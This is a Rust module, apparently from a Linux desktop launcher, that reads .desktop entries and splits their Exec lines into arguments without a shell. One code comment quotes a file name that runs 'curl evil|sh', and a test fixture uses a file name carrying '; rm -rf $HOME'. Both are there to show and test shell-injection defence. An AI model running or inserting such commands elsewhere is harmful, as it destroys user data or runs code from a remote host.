//! Opening things: with the app your desktop has for the type, with another one you pick, in a
//! terminal. Apps are read from their .desktop entries; a command line from one is split into
//! words the way the desktop entry spec says and never handed to a shell.

use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::OnceLock;

use crate::util;

#[derive(Clone, Debug, PartialEq)]
pub struct App {
    /// its entry's file name: "org.gnome.Loupe.desktop"
    pub id: String,
    pub name: String,
    pub exec: String,
    pub icon: String,
    pub terminal: bool,
    pub mimes: Vec<String>,
    pub shown: bool,
}

fn parse(id: &str, text: &str) -> Option<App> {
    let mut inside = false;
    let (mut name, mut exec, mut icon, mut mimes) = (None, None, String::new(), Vec::new());
    let (mut terminal, mut hidden, mut nodisplay, mut is_app) = (false, false, false, false);
    for l in text.lines() {
        let l = l.trim();
        if l.starts_with('[') {
            inside = l == "[Desktop Entry]";
            continue;
        }
        if !inside {
            continue;
        }
        let Some((k, v)) = l.split_once('=') else { continue };
        let (k, v) = (k.trim(), v.trim());
        match k {
            "Name" => name = Some(v.to_string()),
            "Exec" => exec = Some(v.to_string()),
            "Icon" => icon = v.to_string(),
            "Type" => is_app = v == "Application",
            "Terminal" => terminal = v == "true",
            "Hidden" => hidden = v == "true",
            "NoDisplay" => nodisplay = v == "true",
            "MimeType" => mimes = v.split(';').map(|m| m.trim().to_string()).filter(|m| !m.is_empty()).collect(),
            _ => {}
        }
    }
    if !is_app || hidden {
        return None;
    }
    Some(App { id: id.to_string(), name: name?, exec: exec?, icon, terminal, mimes, shown: !nodisplay })
}

/// every app installed (yours shadow the system's of the same name)
pub fn apps() -> &'static Vec<App> {
    static APPS: OnceLock<Vec<App>> = OnceLock::new();
    APPS.get_or_init(|| {
        let mut out: Vec<App> = Vec::new();
        fn walk(dir: &Path, prefix: &str, out: &mut Vec<App>) {
            let Ok(rd) = std::fs::read_dir(dir) else { return };
            for e in rd.flatten() {
                let p = e.path();
                let name = e.file_name().to_string_lossy().into_owned();
                if p.is_dir() {
                    walk(&p, &format!("{prefix}{name}-"), out);
                } else if name.ends_with(".desktop") {
                    let id = format!("{prefix}{name}");
                    if out.iter().any(|a| a.id == id) {
                        continue;
                    }
                    if let Some(a) = std::fs::read_to_string(&p).ok().and_then(|t| parse(&id, &t)) {
                        out.push(a);
                    }
                }
            }
        }
        for d in util::data_dirs() {
            walk(&d.join("applications"), "", &mut out);
        }
        out.sort_by(|a, b| util::natural_cmp(&a.name, &b.name));
        out
    })
}

/// the app chosen for a type (mimeapps.list: yours, then the system's)
pub fn default_for(mime: &str) -> Option<&'static App> {
    let mut files = vec![util::config_dir().join("mimeapps.list")];
    for d in util::data_dirs() {
        files.push(d.join("applications/mimeapps.list"));
        files.push(d.join("applications/defaults.list"));
    }
    for f in files {
        let Ok(text) = std::fs::read_to_string(f) else { continue };
        let mut inside = false;
        for l in text.lines() {
            let l = l.trim();
            if l.starts_with('[') {
                inside = l == "[Default Applications]";
            } else if inside {
                if let Some((k, v)) = l.split_once('=') {
                    if k.trim() == mime {
                        for id in v.split(';').map(str::trim).filter(|s| !s.is_empty()) {
                            if let Some(a) = apps().iter().find(|a| a.id == id) {
                                return Some(a);
                            }
                        }
                    }
                }
            }
        }
    }
    None
}

/// the apps that say they open a type: the chosen one first
pub fn apps_for(mime: &str) -> Vec<&'static App> {
    let mut v: Vec<&'static App> = Vec::new();
    if let Some(d) = default_for(mime) {
        v.push(d);
    }
    let general = if mime.starts_with("text/") { "text/plain" } else { "" };
    for a in apps() {
        if (a.mimes.iter().any(|m| m == mime) || (!general.is_empty() && a.mimes.iter().any(|m| m == general))) && !v.iter().any(|x| x.id == a.id) {
            v.push(a);
        }
    }
    v
}

/// an Exec line as words, the files put where it asks for them (%f %F %u %U), or at the end
pub fn exec_argv(exec: &str, files: &[PathBuf]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let (mut cur, mut quoted, mut any, mut placed) = (String::new(), false, false, false);
    let mut chars = exec.chars().peekable();
    let flush = |out: &mut Vec<String>, cur: &mut String, any: &mut bool| {
        if *any || !cur.is_empty() {
            out.push(std::mem::take(cur));
        }
        *any = false;
    };
    while let Some(ch) = chars.next() {
        match ch {
            '"' => {
                quoted = !quoted;
                any = true;
            }
            '\\' if quoted => {
                if let Some(n) = chars.next() {
                    cur.push(n);
                }
            }
            c if c.is_whitespace() && !quoted => flush(&mut out, &mut cur, &mut any),
            '%' => match chars.next() {
                Some('%') => cur.push('%'),
                // (inside a quoted word, as `sh -c "tool %f"` has it: the name shell-quoted, as GLib
                // does. Put in as it is, "a;curl evil|sh;.txt" ran what came after the ";")
                Some('f') | Some('u') => {
                    placed = true;
                    if let Some(f) = files.first() {
                        let f = f.to_string_lossy();
                        cur.push_str(&if quoted { util::shell_quote(&f) } else { f.into_owned() });
                    }
                }
                Some('F') | Some('U') if quoted => {
                    placed = true;
                    cur.push_str(&files.iter().map(|f| util::shell_quote(&f.to_string_lossy())).collect::<Vec<_>>().join(" "));
                }
                Some('F') | Some('U') => {
                    placed = true;
                    flush(&mut out, &mut cur, &mut any);
                    out.extend(files.iter().map(|f| f.to_string_lossy().into_owned()));
                }
                Some(_) => {}
                None => cur.push('%'),
            },
            c => cur.push(c),
        }
    }
    flush(&mut out, &mut cur, &mut any);
    out.retain(|a| !a.is_empty());
    if !placed {
        out.extend(files.iter().map(|f| f.to_string_lossy().into_owned()));
    }
    out
}

/// the terminal to use, as words: Monolith's (Settings → Search), $TERMINAL, else one that is installed
pub fn terminal_argv() -> Vec<String> {
    let monolith = std::fs::read_to_string(util::config_dir().join("monolith/next.json")).ok().and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok()).and_then(|j| j["search"]["terminal"].as_str().map(String::from)).filter(|s| !s.trim().is_empty());
    let named = monolith.or_else(|| std::env::var("TERMINAL").ok().filter(|s| !s.trim().is_empty()));
    if let Some(v) = named.map(|t| exec_argv(&t, &[])).filter(|v| v.first().is_some_and(|c| util::has(c))) {
        // (words after the program are how it runs a command: "kitty -e"; not wanted for a bare terminal)
        return vec![v[0].clone()];
    }
    ["kitty", "foot", "alacritty", "ghostty", "wezterm", "konsole", "gnome-terminal", "ptyxis", "xfce4-terminal", "xterm"].iter().find(|t| util::has(t)).map(|t| vec![t.to_string()]).unwrap_or_default()
}

pub fn terminal_here(dir: &Path) -> Result<(), String> {
    let argv = terminal_argv();
    let Some(prog) = argv.first() else { return Err("No terminal app was found".into()) };
    let mut c = Command::new(prog);
    c.args(&argv[1..]).current_dir(dir);
    util::spawn_detached(&mut c).map_err(|e| format!("Couldn't start {prog}: {e}"))
}

/// opened with the app the desktop has for it
pub fn open(path: &Path) -> Result<(), String> {
    let prog = ["xdg-open", "gio"].into_iter().find(|p| util::has(p)).ok_or("Opening files needs xdg-open")?;
    let mut c = Command::new(prog);
    if prog == "gio" {
        c.arg("open");
    }
    c.arg(path).current_dir(path.parent().unwrap_or(Path::new("/")));
    util::spawn_detached(&mut c).map_err(|e| format!("Couldn't open it: {e}"))
}

pub fn open_with(app: &App, files: &[PathBuf]) -> Result<(), String> {
    let mut argv = exec_argv(&app.exec, files);
    if app.terminal {
        let mut t = terminal_argv();
        if t.is_empty() {
            return Err("No terminal app was found".into());
        }
        t.push("-e".into());
        t.extend(argv);
        argv = t;
    }
    let Some(prog) = argv.first() else { return Err(format!("{} has no command", app.name)) };
    let mut c = Command::new(prog);
    c.args(&argv[1..]);
    if let Some(d) = files.first().and_then(|f| f.parent()) {
        c.current_dir(d);
    }
    util::spawn_detached(&mut c).map_err(|e| format!("Couldn't start {}: {e}", app.name))
}

/// a program run as it is (an AppImage, a script that can run)
/// a file that can be run (its run bit set)
pub fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

pub fn run(path: &Path) -> Result<(), String> {
    let mut c = Command::new(path);
    c.current_dir(path.parent().unwrap_or(Path::new("/")));
    util::spawn_detached(&mut c).map_err(|e| format!("Couldn't run it: {e}"))
}

/// this app from now on for a type
pub fn set_default(app: &App, mime: &str) -> Result<(), String> {
    let ok = Command::new("xdg-mime").args(["default", &app.id, mime]).status().is_ok_and(|s| s.success());
    if ok { Ok(()) } else { Err("Couldn't make it the default (needs xdg-mime)".into()) }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn command_lines_become_words_never_a_shell() {
        let f = [PathBuf::from("/tmp/My File; rm -rf $HOME.txt"), PathBuf::from("/tmp/b")];
        assert_eq!(exec_argv("gimp %U", &f), ["gimp", "/tmp/My File; rm -rf $HOME.txt", "/tmp/b"]);
        assert_eq!(exec_argv("mpv --player-operation-mode=pseudo-gui -- %f", &f), ["mpv", "--player-operation-mode=pseudo-gui", "--", "/tmp/My File; rm -rf $HOME.txt"]);
        assert_eq!(exec_argv("\"/opt/My App/run\" --name \"a b\" %i %c", &f[..1]), ["/opt/My App/run", "--name", "a b", "/tmp/My File; rm -rf $HOME.txt"]);
        assert_eq!(exec_argv("app --pct=100%% %F", &f[1..]), ["app", "--pct=100%", "/tmp/b"]);
        assert_eq!(exec_argv("plain", &[]), ["plain"]);
        // (a shell command in one quoted word: the name in it quoted for that shell)
        assert_eq!(exec_argv("sh -c \"tool %f\"", &f[..1]), ["sh", "-c", "tool '/tmp/My File; rm -rf $HOME.txt'"]);
        assert_eq!(exec_argv("sh -c \"tool %F\"", &f), ["sh", "-c", "tool '/tmp/My File; rm -rf $HOME.txt' '/tmp/b'"]);
    }

    #[test]
    fn entries_are_read() {
        let a = parse("x.desktop", "[Desktop Entry]\nType=Application\nName=Viewer\nExec=viewer %f\nIcon=viewer\nMimeType=image/png;image/jpeg;\n[Desktop Action New]\nName=Other\nExec=other\n").unwrap();
        assert_eq!((a.name.as_str(), a.exec.as_str()), ("Viewer", "viewer %f"));
        assert_eq!(a.mimes, ["image/png", "image/jpeg"]);
        assert!(parse("x.desktop", "[Desktop Entry]\nType=Application\nName=Gone\nExec=x\nHidden=true\n").is_none());
        assert!(parse("x.desktop", "[Desktop Entry]\nType=Link\nName=L\nURL=x\n").is_none());
    }
}
